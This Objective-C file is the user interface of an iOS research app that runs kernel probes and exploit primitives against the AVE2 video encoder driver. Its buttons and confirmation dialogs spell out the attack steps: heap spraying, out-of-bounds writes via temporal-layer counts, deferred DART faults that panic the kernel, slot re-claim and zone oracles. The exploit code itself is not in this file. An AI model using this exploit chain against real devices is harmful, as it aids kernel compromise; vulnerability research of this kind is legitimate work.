/*
 * ResearchViewController.m — AVE2 Research IPA UI
 *
 * Tiered test runner with real-time log output.
 * Tier 3 (AlphaLayerID=255 panic trigger) requires explicit confirmation.
 */

#import "ResearchViewController.h"
#import "AVE2Probe.h"
#import "AVE2Exploit.h"
#include <sys/utsname.h>

@interface ResearchViewController () <UIDocumentInteractionControllerDelegate>
@property (nonatomic, strong) UITextView *logView;
@property (nonatomic, strong) UIStackView *buttonStack;
@property (nonatomic, strong) NSMutableArray<ProbeResult *> *allResults;
@property (nonatomic, strong) NSMutableArray<ExploitResult *> *exploitResults;
@property (nonatomic, strong) UIDocumentInteractionController *docController;
@property (nonatomic, assign) BOOL running;
@end

@implementation ResearchViewController

- (void)viewDidLoad {
    [super viewDidLoad];
    self.title = @"AVE2 Research";
    self.view.backgroundColor = [UIColor systemBackgroundColor];
    self.allResults = [NSMutableArray array];
    self.exploitResults = [NSMutableArray array];

    [self setupUI];
    [self logSystem];
}

- (void)setupUI {
    // Log view
    self.logView = [[UITextView alloc] init];
    self.logView.editable = NO;
    self.logView.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightRegular];
    self.logView.textColor = [UIColor labelColor];
    self.logView.backgroundColor = [UIColor secondarySystemBackgroundColor];
    self.logView.layer.cornerRadius = 8;
    self.logView.translatesAutoresizingMaskIntoConstraints = NO;
    self.logView.alwaysBounceVertical = YES;

    // Buttons
    self.buttonStack = [[UIStackView alloc] init];
    self.buttonStack.axis = UILayoutConstraintAxisVertical;
    self.buttonStack.spacing = 8;
    self.buttonStack.translatesAutoresizingMaskIntoConstraints = NO;

    // Section header: Probes
    UILabel *probeHeader = [[UILabel alloc] init];
    probeHeader.text = @"─── PROBES ───";
    probeHeader.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightBold];
    probeHeader.textColor = [UIColor secondaryLabelColor];
    probeHeader.textAlignment = NSTextAlignmentCenter;
    [self.buttonStack addArrangedSubview:probeHeader];

    struct { NSString *title; SEL action; UIColor *color; } buttons[] = {
        {@"▶ Full Sweep (Safe)", @selector(runFullSweep), UIColor.systemBlueColor},
        {@"T1: Temporal Layer OOB", @selector(runTier1), UIColor.systemTealColor},
        {@"T1b: log2_max Overflow", @selector(runTier1b), UIColor.systemTealColor},
        {@"T2: VPS/SPS/PPS Bounds", @selector(runTier2), UIColor.systemTealColor},
        {@"T4: IOKit Direct", @selector(runTier4), UIColor.systemIndigoColor},
        {@"T5: chroot(2)", @selector(runTier5), UIColor.systemIndigoColor},
        {@"⚠ T3: Panic Trigger", @selector(confirmTier3), UIColor.systemRedColor},
    };

    for (int i = 0; i < 7; i++) {
        UIButton *btn = [UIButton buttonWithType:UIButtonTypeSystem];
        [btn setTitle:buttons[i].title forState:UIControlStateNormal];
        [btn addTarget:self action:buttons[i].action forControlEvents:UIControlEventTouchUpInside];
        btn.titleLabel.font = [UIFont systemFontOfSize:15 weight:UIFontWeightMedium];
        btn.backgroundColor = buttons[i].color;
        [btn setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
        btn.layer.cornerRadius = 8;
        btn.contentEdgeInsets = UIEdgeInsetsMake(10, 16, 10, 16);
        [self.buttonStack addArrangedSubview:btn];
    }

    // Section header: Exploits
    UILabel *exploitHeader = [[UILabel alloc] init];
    exploitHeader.text = @"─── EXPLOIT PRIMITIVES ───";
    exploitHeader.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightBold];
    exploitHeader.textColor = [UIColor systemRedColor];
    exploitHeader.textAlignment = NSTextAlignmentCenter;
    [self.buttonStack addArrangedSubview:exploitHeader];

    struct { NSString *title; SEL action; UIColor *color; } exploitBtns[] = {
        {@"🔧 Heap Spray (8MB)", @selector(runHeapSpray), UIColor.systemPurpleColor},
        {@"🔧 Temporal OOB Write", @selector(runTemporalOOB), UIColor.systemPurpleColor},
        {@"⚡ Full Temporal Primitive", @selector(confirmTemporalPrimitive), [UIColor colorWithRed:0.8 green:0.2 blue:0.4 alpha:1.0]},
        {@"💣 Arm DART Fault", @selector(confirmDARTArm), [UIColor colorWithRed:0.7 green:0.1 blue:0.1 alpha:1.0]},
        {@"🔄 DART Re-claim (8MB)", @selector(runDARTReclaim), UIColor.systemPurpleColor},
        {@"💥 Full DART Primitive", @selector(confirmDARTPrimitive), [UIColor colorWithRed:0.7 green:0.1 blue:0.1 alpha:1.0]},
        {@"🔬 Zone Oracle", @selector(confirmZoneOracle), [UIColor colorWithRed:0.1 green:0.6 blue:0.5 alpha:1.0]},
        {@"🧬 Encode-Side Oracle", @selector(confirmEncodeSideOracle), [UIColor colorWithRed:0.1 green:0.4 blue:0.7 alpha:1.0]},
        {@"🔥 Extended Temporal OOB", @selector(confirmExtendedTemporalOOB), [UIColor colorWithRed:0.9 green:0.3 blue:0.1 alpha:1.0]},
        {@"🧪 RepFormatIndex OOB", @selector(confirmRepFormatIndexOOB), [UIColor colorWithRed:0.2 green:0.6 blue:0.8 alpha:1.0]},
    };

    for (int i = 0; i < 10; i++) {
        UIButton *btn = [UIButton buttonWithType:UIButtonTypeSystem];
        [btn setTitle:exploitBtns[i].title forState:UIControlStateNormal];
        [btn addTarget:self action:exploitBtns[i].action forControlEvents:UIControlEventTouchUpInside];
        btn.titleLabel.font = [UIFont systemFontOfSize:15 weight:UIFontWeightMedium];
        btn.backgroundColor = exploitBtns[i].color;
        [btn setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
        btn.layer.cornerRadius = 8;
        btn.contentEdgeInsets = UIEdgeInsetsMake(10, 16, 10, 16);
        [self.buttonStack addArrangedSubview:btn];
    }

    // Export button at bottom
    UIButton *exportBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    [exportBtn setTitle:@"📋 Export All JSON" forState:UIControlStateNormal];
    [exportBtn addTarget:self action:@selector(exportJSON) forControlEvents:UIControlEventTouchUpInside];
    exportBtn.titleLabel.font = [UIFont systemFontOfSize:15 weight:UIFontWeightMedium];
    exportBtn.backgroundColor = UIColor.systemOrangeColor;
    [exportBtn setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
    exportBtn.layer.cornerRadius = 8;
    exportBtn.contentEdgeInsets = UIEdgeInsetsMake(10, 16, 10, 16);
    [self.buttonStack addArrangedSubview:exportBtn];

    // Scroll wrapper for buttons
    UIScrollView *btnScroll = [[UIScrollView alloc] init];
    btnScroll.translatesAutoresizingMaskIntoConstraints = NO;
    btnScroll.showsVerticalScrollIndicator = NO;
    [btnScroll addSubview:self.buttonStack];

    [self.view addSubview:self.logView];
    [self.view addSubview:btnScroll];

    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        // Buttons at top
        [btnScroll.topAnchor constraintEqualToAnchor:safe.topAnchor constant:8],
        [btnScroll.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:16],
        [btnScroll.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-16],
        [btnScroll.heightAnchor constraintEqualToConstant:320],

        [self.buttonStack.topAnchor constraintEqualToAnchor:btnScroll.topAnchor],
        [self.buttonStack.leadingAnchor constraintEqualToAnchor:btnScroll.leadingAnchor],
        [self.buttonStack.trailingAnchor constraintEqualToAnchor:btnScroll.trailingAnchor],
        [self.buttonStack.bottomAnchor constraintEqualToAnchor:btnScroll.bottomAnchor],
        [self.buttonStack.widthAnchor constraintEqualToAnchor:btnScroll.widthAnchor],

        // Log below
        [self.logView.topAnchor constraintEqualToAnchor:btnScroll.bottomAnchor constant:8],
        [self.logView.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:16],
        [self.logView.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-16],
        [self.logView.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor constant:-8],
    ]];
}

- (void)logSystem {
    struct utsname sys;
    uname(&sys);
    NSString *model = [NSString stringWithUTF8String:sys.machine];
    NSString *release = [NSString stringWithUTF8String:sys.release];
    NSString *version = [[UIDevice currentDevice] systemVersion];

    [self appendLog:[NSString stringWithFormat:
        @"═══ AVE2 Research Probe ═══\n"
        @"Device: %@ | iOS %@ | kernel %@\n"
        @"uid=%d pid=%d\n"
        @"Container: %@\n"
        @"═══════════════════════════\n",
        model, version, release,
        getuid(), getpid(), NSHomeDirectory()]];
}

#pragma mark - Runners

- (void)runFullSweep {
    if (self.running) return;
    [self runAsync:@"Full Sweep" block:^NSArray<ProbeResult *> *(ProbeProgressBlock p) {
        return [AVE2Probe runFullSweep:p];
    }];
}

- (void)runTier1 {
    if (self.running) return;
    [self runAsync:@"Tier 1: Temporal Layer OOB" block:^NSArray<ProbeResult *> *(ProbeProgressBlock p) {
        return [AVE2Probe probeTemporalLayerOOB:p];
    }];
}

- (void)runTier1b {
    if (self.running) return;
    [self runAsync:@"Tier 1b: log2_max Overflow" block:^NSArray<ProbeResult *> *(ProbeProgressBlock p) {
        return [AVE2Probe probeLog2MaxOverflow:p];
    }];
}

- (void)runTier2 {
    if (self.running) return;
    [self runAsync:@"Tier 2: VPS/SPS/PPS Bounds" block:^NSArray<ProbeResult *> *(ProbeProgressBlock p) {
        return [AVE2Probe probeVPSSPSPPSBounds:p];
    }];
}

- (void)runTier4 {
    if (self.running) return;
    [self runAsync:@"Tier 4: IOKit Direct" block:^NSArray<ProbeResult *> *(ProbeProgressBlock p) {
        return [AVE2Probe probeIOKitDirect:p];
    }];
}

- (void)runTier5 {
    if (self.running) return;
    [self runAsync:@"Tier 5: chroot(2)" block:^NSArray<ProbeResult *> *(ProbeProgressBlock p) {
        return [AVE2Probe probeChrootEntitlement:p];
    }];
}

- (void)confirmTier3 {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"⚠ Kernel Panic Warning"
        message:@"Tier 3 encodes with AlphaLayerID=255. If the bug exists "
                @"on this firmware, your device WILL kernel panic 90-160 "
                @"seconds after the encode.\n\nYour device will reboot. "
                @"Check Analytics Data for the panic log afterward.\n\n"
                @"Are you sure?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Send It"
        style:UIAlertActionStyleDestructive handler:^(UIAlertAction *a) {
        [self runAsync:@"Tier 3: AlphaLayerID=255 Panic" block:^NSArray<ProbeResult *> *(ProbeProgressBlock p) {
            return [AVE2Probe probeAlphaLayerSentinel:p];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

#pragma mark - Exploit Runners

- (void)runHeapSpray {
    if (self.running) return;
    [self runExploitAsync:@"Heap Spray (8MB)" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
        return [AVE2Exploit heapSpray:p spraySize:8];
    }];
}

- (void)runTemporalOOB {
    if (self.running) return;
    [self runExploitAsync:@"Temporal OOB Write" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
        return [AVE2Exploit triggerTemporalOOBWrite:p];
    }];
}

- (void)confirmTemporalPrimitive {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"⚡ Temporal OOB Primitive"
        message:@"This runs the full temporal OOB exploit chain:\n\n"
                @"1. Spray kernel heap with AVE2 sessions\n"
                @"2. Poke holes for landing zones\n"
                @"3. Trigger NumberOfTemporalLayers=8 OOB write\n"
                @"4. Verify corruption in adjacent sessions\n\n"
                @"This may cause a kernel panic if the OOB write "
                @"corrupts a critical kernel structure.\n\n"
                @"Proceed?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Execute"
        style:UIAlertActionStyleDestructive handler:^(UIAlertAction *a) {
        [self runExploitAsync:@"Full Temporal Primitive" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
            return [AVE2Exploit executeTemporalPrimitive:p
                                           sprayPattern:0xDEADBEEFCAFEF00D
                                              spraySize:8];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

- (void)confirmDARTArm {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"💣 Arm DART Fault"
        message:@"This arms the deferred DART fault using AlphaLayerID=255.\n\n"
                @"The firmware will reject the encode but leave the DMA "
                @"descriptor armed. The stale DART PTEs will cause a "
                @"kernel panic in 90-160 seconds unless the DVA slot "
                @"is re-claimed.\n\n"
                @"Run the DART Re-claim step immediately after to "
                @"capture the write, or let it fire for a panic log.\n\n"
                @"Proceed?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Arm It"
        style:UIAlertActionStyleDestructive handler:^(UIAlertAction *a) {
        [self runExploitAsync:@"DART Arm" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
            return [AVE2Exploit armDARTFault:p];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

- (void)runDARTReclaim {
    if (self.running) return;
    [self runExploitAsync:@"DART Re-claim (8MB)" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
        return [AVE2Exploit reclaimDARTSlot:p reclaimSize:8];
    }];
}

- (void)confirmDARTPrimitive {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"💥 Full DART Re-claim"
        message:@"Reworked DART re-claim with encode-side oracle:\n\n"
                @"1. Arm 4 DART faults (keep sessions alive)\n"
                @"2. Spray 32+ re-claim sessions\n"
                @"3. Baseline encode-side oracle on all re-claim sessions\n"
                @"4. WAIT 200 SECONDS for deferred fault window\n"
                @"5. Re-encode and compare for DMA corruption\n\n"
                @"Two outcomes:\n"
                @"• Re-claim succeeds → no panic, DMA writes detected\n"
                @"• Re-claim fails → kernel panic during wait\n\n"
                @"⏱ This takes ~3.5 minutes. Keep screen on.\n\n"
                @"Proceed?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Execute (3.5 min)"
        style:UIAlertActionStyleDestructive handler:^(UIAlertAction *a) {
        [self runExploitAsync:@"Full DART Re-claim" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
            return [AVE2Exploit executeDARTPrimitive:p reclaimSize:8];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

- (void)confirmZoneOracle {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"🔬 Zone Oracle"
        message:@"Maps the OOB write's exact impact on adjacent allocations:\n\n"
                @"Phase A: Property Oracle\n"
                @"  → Check ALL readable VT session properties for corruption\n"
                @"  → Map which kernel struct fields get hit and by how much\n\n"
                @"Phase B: Mach OOL Probe\n"
                @"  → Test if OOL message data is in the same kalloc zone\n\n"
                @"Phase C: Pipe Buffer Probe\n"
                @"  → Test if pipe(2) buffers are in the same zone\n\n"
                @"No panic risk — reads and writes only within controlled objects.\n\n"
                @"Run?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Map It"
        style:UIAlertActionStyleDefault handler:^(UIAlertAction *a) {
        [self runExploitAsync:@"Zone Oracle" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
            return [AVE2Exploit executeZoneOracle:p];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

- (void)confirmEncodeSideOracle {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"🧬 Encode-Side Oracle"
        message:@"Multi-resolution encode oracle — runs at 3 resolutions "
                @"(320x240, 640x480, 1280x720) to hit different kalloc buckets:\n\n"
                @"Per resolution:\n"
                @"  1. Baseline encode on clean victims\n"
                @"  2. Fire OOB to corrupt internals\n"
                @"  3. Re-encode and compare output\n"
                @"  4. Teardown and watch for UAF\n\n"
                @"Low panic risk. Takes ~2-3 seconds.\n\n"
                @"Run?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Probe It"
        style:UIAlertActionStyleDefault handler:^(UIAlertAction *a) {
        [self runExploitAsync:@"Encode-Side Oracle" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
            return [AVE2Exploit executeEncodeSideOracle:p];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

- (void)confirmExtendedTemporalOOB {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"🔥 Extended Temporal OOB"
        message:@"Push NumberOfTemporalLayers past 8 to write at deeper offsets:\n\n"
                @"• layers=8 → offset +1 (baseline, known inert)\n"
                @"• layers=9 → offset +2\n"
                @"• layers=10 → offset +3\n"
                @"• layers=11 → offset +4\n"
                @"• layers=12 → offset +5\n\n"
                @"Each offset hits a different struct field. Uses encode-side oracle "
                @"methodology to detect output changes, encode errors, or teardown anomalies.\n\n"
                @"Low-moderate risk. High values may be firmware-rejected.\n\n"
                @"Run?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Extend It"
        style:UIAlertActionStyleDefault handler:^(UIAlertAction *a) {
        [self runExploitAsync:@"Extended Temporal OOB" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
            return [AVE2Exploit executeExtendedTemporalOOB:p];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

- (void)confirmRepFormatIndexOOB {
    if (self.running) return;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"🧪 RepFormatIndex OOB"
        message:@"Test RepFormatIndex values 2-255 (past rep_format[] array bounds).\n\n"
                @"This is a READ OOB — firmware reads garbage width/height/chroma/bitdepth "
                @"from past the array, which should produce observable encode output changes.\n\n"
                @"Combined with NumberOfTemporalLayers=8 (write OOB) for maximum impact.\n\n"
                @"Indices tested: 2, 3, 4, 8, 16, 32, 64, 128, 255\n\n"
                @"Low risk — read OOB unlikely to panic.\n\n"
                @"Run?"
        preferredStyle:UIAlertControllerStyleAlert];

    [alert addAction:[UIAlertAction actionWithTitle:@"Cancel"
        style:UIAlertActionStyleCancel handler:nil]];
    [alert addAction:[UIAlertAction actionWithTitle:@"Fire It"
        style:UIAlertActionStyleDefault handler:^(UIAlertAction *a) {
        [self runExploitAsync:@"RepFormatIndex OOB" block:^NSArray<ExploitResult *> *(ExploitProgressBlock p) {
            return [AVE2Exploit executeRepFormatIndexOOB:p];
        }];
    }]];

    [self presentViewController:alert animated:YES completion:nil];
}

- (void)runExploitAsync:(NSString *)label block:(NSArray<ExploitResult *> *(^)(ExploitProgressBlock))work {
    self.running = YES;
    [self setButtonsEnabled:NO];
    [self appendLog:[NSString stringWithFormat:@"\n━━━ EXPLOIT: %@ ━━━\n", label]];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSArray<ExploitResult *> *results = work(^(ExploitResult *r) {
            dispatch_async(dispatch_get_main_queue(), ^{
                [self appendLog:[r description]];
            });
        });

        dispatch_async(dispatch_get_main_queue(), ^{
            [self.exploitResults addObjectsFromArray:results];

            int ok = 0, fail = 0;
            for (ExploitResult *r in results) {
                if (r.success) ok++; else fail++;
            }
            [self appendLog:[NSString stringWithFormat:
                @"━━━ Exploit done: %d OK, %d FAIL ━━━\n", ok, fail]];

            self.running = NO;
            [self setButtonsEnabled:YES];
        });
    });
}

#pragma mark - Probe Runners

- (void)runAsync:(NSString *)label block:(NSArray<ProbeResult *> *(^)(ProbeProgressBlock))work {
    self.running = YES;
    [self setButtonsEnabled:NO];
    [self appendLog:[NSString stringWithFormat:@"\n━━━ %@ ━━━\n", label]];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSArray<ProbeResult *> *results = work(^(ProbeResult *r) {
            dispatch_async(dispatch_get_main_queue(), ^{
                [self appendLog:[r description]];
            });
        });

        dispatch_async(dispatch_get_main_queue(), ^{
            [self.allResults addObjectsFromArray:results];

            // Summary
            int accepted = 0, rejected = 0, errors = 0;
            for (ProbeResult *r in results) {
                switch (r.status) {
                    case ProbeStatusAccepted: accepted++; break;
                    case ProbeStatusRejected: rejected++; break;
                    default: errors++; break;
                }
            }
            [self appendLog:[NSString stringWithFormat:
                @"━━━ Done: %d accepted, %d rejected, %d errors ━━━\n",
                accepted, rejected, errors]];

            self.running = NO;
            [self setButtonsEnabled:YES];
        });
    });
}

#pragma mark - Export

- (void)exportJSON {
    if (self.allResults.count == 0 && self.exploitResults.count == 0) {
        [self appendLog:@"\n[!] No results to export. Run a test first.\n"];
        return;
    }

    // Merge probe and exploit results into one JSON
    NSMutableDictionary *root = [NSMutableDictionary dictionary];

    if (self.allResults.count > 0) {
        NSData *probeJSON = [AVE2Probe exportResultsAsJSON:self.allResults];
        if (probeJSON) {
            id probeObj = [NSJSONSerialization JSONObjectWithData:probeJSON
                options:0 error:nil];
            if (probeObj) root[@"probes"] = probeObj;
        }
    }

    if (self.exploitResults.count > 0) {
        NSData *exploitJSON = [AVE2Exploit
            exportExploitResultsAsJSON:self.exploitResults];
        if (exploitJSON) {
            id exploitObj = [NSJSONSerialization JSONObjectWithData:exploitJSON
                options:0 error:nil];
            if (exploitObj) root[@"exploits"] = exploitObj;
        }
    }

    NSError *err = nil;
    NSData *json = [NSJSONSerialization dataWithJSONObject:root
        options:NSJSONWritingPrettyPrinted error:&err];
    if (!json) {
        [self appendLog:[NSString stringWithFormat:
            @"\n[!] JSON serialization failed: %@\n", err.localizedDescription]];
        return;
    }

    NSString *path = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"ave2_research_results.json"];
    [json writeToFile:path atomically:YES];

    NSURL *url = [NSURL fileURLWithPath:path];
    self.docController = [UIDocumentInteractionController
        interactionControllerWithURL:url];
    self.docController.delegate = self;
    self.docController.UTI = @"public.json";

    UIView *btn = self.buttonStack.arrangedSubviews.lastObject;
    [self.docController presentOptionsMenuFromRect:btn.bounds
        inView:btn animated:YES];

    [self appendLog:[NSString stringWithFormat:
        @"\n[✓] Exported %lu probe + %lu exploit results to JSON\n",
        (unsigned long)self.allResults.count,
        (unsigned long)self.exploitResults.count]];
}

#pragma mark - Helpers

- (void)appendLog:(NSString *)text {
    self.logView.text = [self.logView.text stringByAppendingString:text];
    self.logView.text = [self.logView.text stringByAppendingString:@"\n"];
    // Auto-scroll
    if (self.logView.text.length > 0) {
        NSRange bottom = NSMakeRange(self.logView.text.length - 1, 1);
        [self.logView scrollRangeToVisible:bottom];
    }
}

- (void)setButtonsEnabled:(BOOL)enabled {
    for (UIView *v in self.buttonStack.arrangedSubviews) {
        if ([v isKindOfClass:[UIButton class]]) {
            ((UIButton *)v).enabled = enabled;
            v.alpha = enabled ? 1.0 : 0.4;
        }
    }
}

#pragma mark - UIDocumentInteractionControllerDelegate

- (UIViewController *)documentInteractionControllerViewControllerForPreview:
    (UIDocumentInteractionController *)controller {
    return self;
}

@end
